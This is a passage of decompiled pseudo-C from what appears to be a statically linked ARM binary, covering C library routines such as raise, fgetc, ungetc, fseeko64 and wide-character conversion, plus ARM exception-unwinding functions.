    iVar1 = __GI_config_open(iVar5 + DAT_0001e2c0);
    if (iVar1 == 0) {
      iVar6 = 0;
    }
    else {
      pcVar4 = (char *)(iVar5 + DAT_0001e2c4);
      iVar5 = iVar5 + DAT_0001e2c8;
      while (iVar3 = __GI_config_read(iVar1,local_24,DAT_0001e2cc,iVar5), iVar3 != 0) {
        iVar3 = strcmp(pcVar4,(char *)*local_24[0]);
        if (iVar3 == 0) {
          iVar6 = iVar6 + 1;
        }
      }
    }
  }
  else {
    iVar7 = iVar5 + DAT_0001e2b4;
    while (iVar2 = __GI_config_read(iVar1,local_24,DAT_0001e2bc,iVar7), iVar2 != 0) {
      pcVar4 = (char *)*local_24[0];
      if ((((*pcVar4 == 'c') && (pcVar4[1] == 'p')) && (pcVar4[2] == 'u')) &&
         ((*(ushort *)((uint)(byte)pcVar4[3] * 2 + *(int *)(iVar5 + iVar3)) & 8) != 0)) {
        iVar6 = iVar6 + 1;
      }
    }
  }
  __GI_config_close(iVar1);
  if (iVar6 == 0) {
    iVar6 = 1;
  }
  return iVar6;
}

// ---- raise @ 0001eda0 ----

int raise(int __sig)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  int extraout_r2;
  uint uVar4;
  int extraout_r3;
  int extraout_r3_00;
  uint uVar5;
  uint uVar6;
  undefined8 uVar7;
  
  iVar1 = __aeabi_read_tp();
  uVar5 = *(uint *)(iVar1 + -0x428);
  uVar2 = *(uint *)(iVar1 + -0x424);
  uVar3 = uVar2;
  if (uVar5 == 0) {
    software_interrupt(0);
    *(uint *)(iVar1 + -0x428) = uVar2;
    uVar5 = uVar2;
  }
  else if (((int)uVar2 < 1) && (uVar3 = uVar5, (uVar2 & 0x7fffffff) != 0)) {
    uVar3 = -uVar2;
  }
  software_interrupt(0);
  uVar2 = uVar5;
  uVar4 = uVar3;
  if (0xfffff000 < uVar3) {
    uVar7 = __aeabi_read_tp(uVar3,uVar5,uVar3,DAT_0001ee84);
    *(int *)((int)uVar7 + *(int *)(extraout_r3 + 0x1ee1c)) = -extraout_r2;
    uVar3 = 0xffffffff;
    uVar2 = (uint)((ulonglong)uVar7 >> 0x20);
    uVar4 = -extraout_r2;
  }
  uVar6 = uVar3;
  if (((uVar3 == 0xffffffff) &&
      (iVar1 = __aeabi_read_tp(0xffffffff,uVar2,uVar4,DAT_0001ee88),
      *(int *)(iVar1 + *(int *)(extraout_r3_00 + 0x1ee40)) == 0x26)) &&
     (software_interrupt(0), uVar6 = uVar5, 0xfffff000 < uVar5)) {
    *(uint *)(iVar1 + *(int *)(DAT_0001ee8c + 0x1ee70)) = -uVar5;
    uVar6 = uVar3;
  }
  return uVar6;
}

// ---- mremap @ 0001fce8 ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((void *)0xfffff000 < __addr) {
    iVar1 = __aeabi_read_tp(__addr,__old_len,__addr,DAT_0001fd28);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fd18)) = -extraout_r2;
    __addr = (void *)0xffffffff;
  }
  return __addr;
}

// ---- wcrtomb @ 0002031c ----

size_t wcrtomb(char *__s,wchar_t __wc,mbstate_t *__ps)

{
  size_t sVar1;
  char acStack_20 [16];
  wchar_t *local_10;
  wchar_t local_c;
  
  if (__s == (char *)0x0) {
    __s = acStack_20;
    __wc = L'\0';
  }
  local_10 = &local_c;
  local_c = __wc;
  sVar1 = wcsnrtombs(__s,&local_10,1,0x10,__ps);
  if (sVar1 == 0) {
    sVar1 = 1;
  }
  return sVar1;
}

// ---- wcsrtombs @ 00020370 ----

size_t wcsrtombs(char *__dst,wchar_t **__src,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  
  sVar1 = wcsnrtombs(__dst,__src,0xffffffff,__len,__ps);
  return sVar1;
}

// ---- wcsnrtombs @ 00020394 ----

size_t wcsnrtombs(char *__dst,wchar_t **__src,size_t __nwc,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  wchar_t *pwVar2;
  int extraout_r2;
  wchar_t wVar3;
  int iVar4;
  char *pcVar5;
  char local_20 [20];
  
  pcVar5 = local_20;
  if ((wchar_t **)__dst == __src || __dst == (char *)0x0) {
    if (__dst == (char *)0x0) {
      __len = 0xffffffff;
      iVar4 = 0;
    }
    else {
      iVar4 = 0;
      pcVar5 = local_20;
    }
  }
  else {
    iVar4 = 1;
    pcVar5 = __dst;
  }
  if (__nwc <= __len) {
    __len = __nwc;
  }
  pwVar2 = *__src;
  sVar1 = __len;
  do {
    if (sVar1 == 0) {
LAB_00020430:
      if (pcVar5 != local_20) {
        *__src = pwVar2;
      }
      return __len - sVar1;
    }
    wVar3 = *pwVar2;
    pwVar2 = pwVar2 + 1;
    if (0x7f < (uint)wVar3) {
      iVar4 = __aeabi_read_tp(sVar1,__src,DAT_0002044c);
      *(undefined4 *)(iVar4 + *(int *)(extraout_r2 + 0x20404)) = 0x54;
      return 0xffffffff;
    }
    *pcVar5 = (char)wVar3;
    if ((wVar3 & 0xffU) == 0) {
      pwVar2 = (wchar_t *)0x0;
      goto LAB_00020430;
    }
    pcVar5 = pcVar5 + iVar4;
    sVar1 = sVar1 - 1;
  } while( true );
}

// ---- scan_getwc @ 00021138 ----

size_t scan_getwc(undefined4 *param_1)

{
  size_t sVar1;
  int iVar2;
  int extraout_r3;
  int iVar3;
  wchar_t local_28;
  char local_21 [5];
  
  iVar3 = param_1[4] + -1;
  param_1[4] = iVar3;
  if (iVar3 < 0) {
    sVar1 = 0xffffffff;
    *(byte *)((int)param_1 + 0x19) = *(byte *)((int)param_1 + 0x19) | 2;
  }
  else {
    sVar1 = 0xfffffffd;
    param_1[4] = 0x7fffffff;
    do {
      iVar2 = __scan_getc(param_1);
      if (iVar2 < 0) break;
      local_21[0] = (char)*param_1;
      sVar1 = mbrtowc(&local_28,local_21,1,(mbstate_t *)(param_1 + 7));
      if (-1 < (int)sVar1) goto LAB_000211d4;
    } while (sVar1 == 0xfffffffe);
    if (sVar1 == 0xfffffffd) {
      local_28 = L'\xffffffff';
      sVar1 = 0xffffffff;
LAB_000211d4:
      param_1[9] = local_28;
    }
    else {
      iVar2 = __aeabi_read_tp();
      *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x211ec)) = 0x54;
      *(undefined1 *)((int)param_1 + 0x1b) = 1;
    }
    param_1[4] = iVar3;
  }
  return sVar1;
}

// ---- sc_getc @ 00021978 ----

void sc_getc(int param_1)

{
  fgetc_unlocked(*(FILE **)(param_1 + 8));
  return;
}

// ---- fgetc @ 000222fc ----

int fgetc(FILE *__stream)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  byte *pbVar3;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  
  if (__stream->_chain == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (__stream->_old_offset != iVar1 + -0x490) {
      uVar2 = 1;
      piVar4 = &__stream->_fileno;
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_0002237c;
        (*(code *)&SUB_ffff0fc0)(0,uVar2);
        uVar2 = extraout_r1;
        piVar4 = extraout_r2;
      } while (!bVar9);
      iVar5 = 0;
LAB_0002237c:
      if (iVar5 != 0) {
        __lll_lock_wait_private(&__stream->_fileno);
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    pbVar3 = (byte *)__stream->_IO_write_base;
    __stream->_flags2 = __stream->_flags2 + 1;
    if (pbVar3 < __stream->_IO_write_end) {
      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
    iVar1 = __stream->_flags2 + -1;
    __stream->_flags2 = iVar1;
    if (iVar1 == 0) {
      __stream->_old_offset = 0;
      do {
        uVar7 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar6 = *piVar4;
          bVar9 = uVar7 <= uVar6;
          if (uVar6 != uVar7) break;
          (*(code *)&SUB_ffff0fc0)(uVar7,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_00;
          uVar6 = uVar7;
        } while (!bVar9);
      } while (uVar6 != uVar7);
      if (1 < (int)uVar6) {
        software_interrupt(0);
      }
    }
  }
  else {
    pbVar3 = (byte *)__stream->_IO_write_base;
    if (pbVar3 < __stream->_IO_write_end) {
      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
  }
  return uVar8;
}

// ---- fgetc_unlocked @ 00022440 ----

int fgetc_unlocked(FILE *__stream)

{
  byte bVar1;
  ushort uVar2;
  FILE *pFVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  int iVar7;
  bool bVar8;
  byte local_11 [5];
  
  pbVar5 = (byte *)__stream->_IO_write_base;
  bVar8 = pbVar5 < __stream->_IO_write_end;
  pFVar3 = __stream;
  pbVar6 = pbVar5;
  if (bVar8) {
    pbVar6 = pbVar5 + 1;
    pFVar3 = (FILE *)(uint)*pbVar5;
  }
  iVar7 = DAT_00022564 + 0x22464;
  if (bVar8) {
    __stream->_IO_write_base = (char *)pbVar6;
    return (int)pFVar3;
  }
  if ((0x80 < ((ushort)__stream->_flags & 0x83)) ||
     (iVar4 = __stdio_trans2r_o(pFVar3,0x80), iVar4 == 0)) {
    uVar2 = (ushort)__stream->_flags;
    if ((uVar2 & 2) != 0) {
      bVar1 = __stream->_shortbuf[(uVar2 & 1) * 4 + -0x23];
      __stream->_IO_backup_base = (char *)0x0;
      *(ushort *)&__stream->_flags = uVar2 - 1;
      return (uint)bVar1;
    }
    pbVar6 = (byte *)__stream->_IO_write_base;
    if ((byte *)__stream->_IO_write_ptr != pbVar6) {
      bVar1 = *pbVar6;
      __stream->_IO_write_base = (char *)(pbVar6 + 1);
      return (uint)bVar1;
    }
    if (__stream->_IO_read_ptr == (char *)0xfffffffe) {
      *(ushort *)&__stream->_flags = uVar2 | 4;
      return -1;
    }
    if ((uVar2 & 0x300) != 0) {
      fflush_unlocked(*(FILE **)(iVar7 + DAT_00022568));
    }
    if (__stream->_IO_read_base == __stream->_IO_read_end) {
      iVar7 = __stdio_READ(__stream,local_11,1);
      if (iVar7 != 0) {
        return (uint)local_11[0];
      }
    }
    else {
      __stream->_IO_write_end = __stream->_IO_read_end;
      iVar7 = __stdio_rfill(__stream);
      if (iVar7 != 0) {
        __stream->_IO_write_end = __stream->_IO_write_ptr;
        bVar1 = *__stream->_IO_write_base;
        __stream->_IO_write_base = __stream->_IO_write_base + 1;
        return (uint)bVar1;
      }
    }
  }
  return -1;
}

// ---- rawmemchr @ 00022bf4 ----

void * rawmemchr(void *__s,int __c)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  uint uVar5;
  
  uVar5 = __c & 0xff;
  while( true ) {
    if (((uint)__s & 3) == 0) {
      uVar2 = uVar5 | uVar5 << 8;
      do {
        do {
          puVar4 = (uint *)__s;
          uVar3 = (uVar2 | uVar2 << 0x10) ^ *puVar4;
          __s = puVar4 + 1;
        } while (((~uVar3 ^ uVar3 + DAT_00022c9c) & DAT_00022ca0) == 0);
        puVar1 = puVar4;
      } while (((((byte)*puVar4 != uVar5) &&
                (puVar1 = (uint *)((int)puVar4 + 1), *(byte *)((int)puVar4 + 1) != uVar5)) &&
               (puVar1 = (uint *)((int)puVar4 + 2), *(byte *)((int)puVar4 + 2) != uVar5)) &&
              (puVar1 = (uint *)((int)puVar4 + 3), *(byte *)((int)puVar4 + 3) != uVar5));
      return puVar1;
    }
    if ((byte)*__s == uVar5) break;
    __s = (void *)((int)__s + 1);
  }
  return (uint *)__s;
}

// ---- mbrtowc @ 00023864 ----

size_t mbrtowc(wchar_t *__pwc,char *__s,size_t __n,mbstate_t *__p)

{
  size_t sVar1;
  char *local_1c;
  wchar_t local_18;
  char local_11 [5];
  
  if (__p == (mbstate_t *)0x0) {
    __p = (mbstate_t *)(DAT_00023908 + 0x23878 + DAT_0002390c);
  }
  if (__s == (char *)0x0) {
    local_11[0] = '\0';
    __s = local_11;
    __pwc = (wchar_t *)0x0;
LAB_000238c0:
    local_1c = __s;
    sVar1 = mbsnrtowcs(&local_18,&local_1c,0xffffffff,1,__p);
    if ((int)sVar1 < 0) {
      return sVar1;
    }
    if (__pwc == (wchar_t *)0x0) {
      return sVar1;
    }
LAB_000238f0:
    *__pwc = local_18;
  }
  else {
    if (*__s == '\0') {
      if (__pwc != (wchar_t *)0x0) {
        sVar1 = 0;
        local_18 = L'\0';
        goto LAB_000238f0;
      }
    }
    else if (__n != 0) goto LAB_000238c0;
    sVar1 = 0;
  }
  return sVar1;
}

// ---- mbsnrtowcs @ 00023910 ----

size_t mbsnrtowcs(wchar_t *__dst,char **__src,size_t __nmc,size_t __len,mbstate_t *__ps)

{
  int extraout_r2;
  size_t sVar1;
  int iVar2;
  wchar_t wVar3;
  byte *pbVar4;
  bool bVar5;
  wchar_t local_c;
  
  if (__ps == (mbstate_t *)0x0) {
    __ps = (mbstate_t *)(DAT_000239ec + 0x2392c + DAT_000239f0);
  }
  if ((mbstate_t *)__dst == __ps || __dst == (wchar_t *)0x0) {
    bVar5 = __dst == (wchar_t *)0x0;
    __dst = &local_c;
    if (bVar5) {
      __len = 0xffffffff;
      iVar2 = 0;
    }
    else {
      iVar2 = 0;
    }
  }
  else {
    iVar2 = 1;
  }
  if (__len < __nmc) {
    __nmc = __len;
  }
  pbVar4 = (byte *)*__src;
  sVar1 = __nmc;
  do {
    if (sVar1 == 0) {
LAB_000239cc:
      if (__dst != &local_c) {
        *__src = (char *)pbVar4;
      }
      return __nmc - sVar1;
    }
    wVar3 = (wchar_t)*pbVar4;
    pbVar4 = pbVar4 + 1;
    *__dst = wVar3;
    if (wVar3 == L'\0') {
      pbVar4 = (byte *)0x0;
      goto LAB_000239cc;
    }
    if (0x7f < (uint)wVar3) {
      iVar2 = __aeabi_read_tp(__dst,__nmc,DAT_000239f4);
      *(undefined4 *)(iVar2 + *(int *)(extraout_r2 + 0x239b0)) = 0x54;
      return 0xffffffff;
    }
    __dst = __dst + iVar2;
    sVar1 = sVar1 - 1;
  } while( true );
}

// ---- fseek @ 000239f8 ----

int fseek(FILE *__stream,__off_t __off,int __whence)

{
  int iVar1;
  
  iVar1 = fseeko64(__stream,(longlong)__off,__whence);
  return iVar1;
}

// ---- ungetc @ 00023a1c ----

int ungetc(int __c,FILE *__stream)

{
  ushort uVar1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  char *pcVar3;
  undefined4 extraout_r1_00;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int *piVar8;
  int iVar9;
  _IO_FILE *p_Var10;
  bool bVar11;
  undefined8 uVar12;
  
  p_Var10 = __stream->_chain;
  if (p_Var10 == (_IO_FILE *)0x0) {
    uVar12 = __aeabi_read_tp();
    iVar5 = (int)((ulonglong)uVar12 >> 0x20);
    iVar9 = (int)uVar12 + -0x490;
    if (*(int *)(iVar5 + 0x40) != iVar9) {
      piVar8 = (int *)(iVar5 + 0x38);
      uVar2 = 1;
      piVar4 = piVar8;
      do {
        iVar5 = *piVar4;
        bVar11 = true;
        if (iVar5 != 0) goto LAB_00023a80;
        (*(code *)&SUB_ffff0fc0)(0,uVar2);
        uVar2 = extraout_r1;
        piVar4 = extraout_r2;
      } while (!bVar11);
      iVar5 = 0;
LAB_00023a80:
      if (iVar5 != 0) {
        __lll_lock_wait_private(piVar8);
      }
      __stream->_old_offset = iVar9;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar3 = __stream->_IO_write_base;
  bVar11 = 0xfffffffe < (uint)__c;
  if (__c != -1) {
    bVar11 = __stream->_IO_write_end <= pcVar3;
  }
  if (((bVar11) || (pcVar3 <= __stream->_IO_read_end)) || ((uint)(byte)pcVar3[-1] != (__c & 0xffU)))
  {
    if ((0x80 < ((ushort)__stream->_flags & 0x83)) ||
       (iVar5 = __stdio_trans2r_o(__stream,0x80), iVar5 == 0)) {
      uVar1 = (ushort)__stream->_flags;
      if ((((uVar1 & 2) == 0) || (((uVar1 & 1) == 0 && (__stream->_IO_backup_base == (char *)0x0))))
         && (__c != -1)) {
        *(short *)&__stream->_flags = (short)((uVar1 + 1) * 0x10000 >> 0x10);
        iVar5 = __stream->_flags;
        __stream->_IO_backup_base = (char *)0x1;
        __stream->_IO_write_end = __stream->_IO_read_end;
        *(int *)(__stream->_shortbuf + (uVar1 + 1 & 1) * 4 + -0x23) = __c;
        *(ushort *)&__stream->_flags = (ushort)iVar5 & 0xfffb;
        goto LAB_00023b70;
      }
    }
    __c = -1;
  }
  else {
    __stream->_IO_write_base = pcVar3 + -1;
    *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xfffb;
  }
LAB_00023b70:
  if ((p_Var10 == (_IO_FILE *)0x0) &&
     (iVar5 = __stream->_flags2 + -1, __stream->_flags2 = iVar5, iVar5 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar2 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar11 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar2);
        uVar2 = extraout_r1_00;
        piVar4 = extraout_r2_00;
        uVar6 = uVar7;
      } while (!bVar11);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return __c;
}

// ---- fseeko64 @ 00023bfc ----

int fseeko64(FILE *__stream,__off64_t __off,int __whence)

{
  int iVar1;
  undefined4 in_r1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  char *pcVar3;
  int *piVar4;
  int *extraout_r2_01;
  uint uVar5;
  uint uVar6;
  int iVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  __off64_t local_28;
  
  if ((uint)__whence < 3) {
    p_Var8 = __stream->_chain;
    local_28 = __off;
    if (p_Var8 == (_IO_FILE *)0x0) {
      iVar7 = __aeabi_read_tp();
      if (__stream->_old_offset != iVar7 + -0x490) {
        uVar2 = 1;
        piVar4 = &__stream->_fileno;
        do {
          iVar1 = *piVar4;
          bVar9 = true;
          if (iVar1 != 0) goto LAB_00023c88;
          (*(code *)&SUB_ffff0fc0)(0,uVar2);
          uVar2 = extraout_r1;
          piVar4 = extraout_r2_00;
        } while (!bVar9);
        iVar1 = 0;
LAB_00023c88:
        if (iVar1 != 0) {
          __lll_lock_wait_private(&__stream->_fileno);
        }
        __stream->_old_offset = iVar7 + -0x490;
      }
      __stream->_flags2 = __stream->_flags2 + 1;
    }
    if (((((__stream->_flags & 0x40) == 0) || (iVar7 = __stdio_wcommit(__stream), iVar7 == 0)) &&
        ((__whence != 1 || (iVar7 = __stdio_adjust_position(__stream,&local_28), -1 < iVar7)))) &&
       (iVar7 = __stdio_seek(__stream,&local_28,__whence), -1 < iVar7)) {
      pcVar3 = __stream->_IO_read_end;
      iVar7 = 0;
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffb8;
      __stream->_IO_buf_base = pcVar3;
      __stream->_IO_write_base = pcVar3;
      __stream->_IO_write_ptr = pcVar3;
      __stream->_IO_write_end = pcVar3;
      __stream->_IO_save_end = (char *)0x0;
      *(undefined1 *)((int)&__stream->_flags + 2) = 0;
    }
    else {
      iVar7 = -1;
    }
    if ((p_Var8 == (_IO_FILE *)0x0) &&
       (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
      __stream->_old_offset = 0;
      do {
        uVar6 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar5 = *piVar4;
          bVar9 = uVar6 <= uVar5;
          if (uVar5 != uVar6) break;
          (*(code *)&SUB_ffff0fc0)(uVar6,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_01;
          uVar5 = uVar6;
        } while (!bVar9);
      } while (uVar5 != uVar6);
      if (1 < (int)uVar5) {
        software_interrupt(0);
      }
    }
  }
  else {
    iVar1 = __aeabi_read_tp(__stream,in_r1,DAT_00023db8);
    iVar7 = -1;
    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x23c24)) = 0x16;
  }
  return iVar7;
}

// ---- unwind_phase2_forced @ 00024e90 ----
_Unwind_Reason_Code
unwind_phase2_forced(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs,int resuming)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  int iVar3;
  _Unwind_State action;
  uint uVar4;
  _Unwind_Reason_Code entry_code;
  code *pcVar5;
  _uw _Var6;
  phase1_vrs next_vrs;
  phase1_vrs saved_vrs;
  
  saved_vrs.core.r[0] = (entry_vrs->core).r[0];
  saved_vrs.core.r[1] = (entry_vrs->core).r[1];
  saved_vrs.core.r[2] = (entry_vrs->core).r[2];
  saved_vrs.core.r[3] = (entry_vrs->core).r[3];
  saved_vrs.core.r[4] = (entry_vrs->core).r[4];
  saved_vrs.core.r[5] = (entry_vrs->core).r[5];
  saved_vrs.core.r[6] = (entry_vrs->core).r[6];
  saved_vrs.core.r[7] = (entry_vrs->core).r[7];
  saved_vrs.core.r[8] = (entry_vrs->core).r[8];
  saved_vrs.core.r[9] = (entry_vrs->core).r[9];
  saved_vrs.core.r[10] = (entry_vrs->core).r[10];
  saved_vrs.core.r[0xb] = (entry_vrs->core).r[0xb];
  saved_vrs.core.r[0xc] = (entry_vrs->core).r[0xc];
  saved_vrs.core.r[0xd] = (entry_vrs->core).r[0xd];
  saved_vrs.core.r[0xe] = (entry_vrs->core).r[0xe];
  saved_vrs.core.r[0xf] = (entry_vrs->core).r[0xf];
  iVar3 = 0;
  pcVar5 = (code *)(ucbp->unwinder_cache).reserved1;
  _Var6 = (ucbp->unwinder_cache).reserved4;
  saved_vrs.demand_save_flags = 0;
  _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  if (resuming != 0) {
    uVar4 = 10;
    goto LAB_00024f08;
  }
  iVar3 = 0;
  while( true ) {
    uVar4 = 9;
LAB_00024f08:
    if (_Var1 == _URC_OK) {
      (ucbp->unwinder_cache).reserved3 = saved_vrs.core.r[0xf];
      memcpy(&next_vrs,&saved_vrs,0x130);
      iVar3 = (*(code *)(ucbp->unwinder_cache).reserved2)(uVar4,ucbp,&next_vrs);
      saved_vrs.prev_sp = next_vrs.core.r[0xd];
    }
    else {
      uVar4 = uVar4 | 0x10;
      saved_vrs.prev_sp = saved_vrs.core.r[0xd];
    }
    iVar2 = (*pcVar5)(1,uVar4,ucbp,ucbp,&saved_vrs,_Var6);
    if (iVar2 != 0) break;
    if (_Var1 != _URC_OK) {
      return _Var1;
    }
    memcpy(&saved_vrs,&next_vrs,0x130);
    if (iVar3 != 8) {
      if (iVar3 != 7) {
        return _URC_FAILURE;
      }
      restore_core_regs(&saved_vrs.core);
    }
    _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  }
  return _URC_FAILURE;
}

// ---- unwind_phase2 @ 00024ffc ----
void unwind_phase2(_Unwind_Control_Block *ucbp,phase2_vrs *vrs)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  _Unwind_Control_Block *ucbp_00;
  phase2_vrs *vrs_00;
  undefined8 uVar3;
  
  do {
    _Var1 = get_eit_entry(ucbp,(vrs->core).r[0xf]);
    if (_Var1 != _URC_OK) goto LAB_00025050;
    (ucbp->unwinder_cache).reserved3 = (vrs->core).r[0xf];
    iVar2 = (*(code *)(ucbp->unwinder_cache).reserved2)(1,ucbp,vrs);
  } while (iVar2 == 8);
  if (iVar2 == 7) {
    uVar3 = restore_core_regs(&vrs->core);
    vrs_00 = (phase2_vrs *)((ulonglong)uVar3 >> 0x20);
    ucbp_00 = (_Unwind_Control_Block *)uVar3;
    (vrs_00->core).r[0xf] = (ucbp_00->unwinder_cache).reserved3;
    if ((ucbp_00->unwinder_cache).reserved1 == 0) {
      iVar2 = (*(code *)(ucbp_00->unwinder_cache).reserved2)(2,ucbp_00,vrs_00);
      if (iVar2 != 7) {
        if (iVar2 != 8) {
          abort();
        }
        unwind_phase2(ucbp_00,vrs_00);
      }
      uVar3 = restore_core_regs(&vrs_00->core);
    }
    unwind_phase2_forced((_Unwind_Control_Block *)uVar3,(phase2_vrs *)((ulonglong)uVar3 >> 0x20),1);
    abort();
  }
LAB_00025050:
  abort();
}

// ---- restore_core_regs @ 00025844 ----

void restore_core_regs(undefined4 *param_1)

{
  (*(code *)param_1[0xf])(*param_1,param_1[1],param_1[2],param_1[3]);
  return;
}
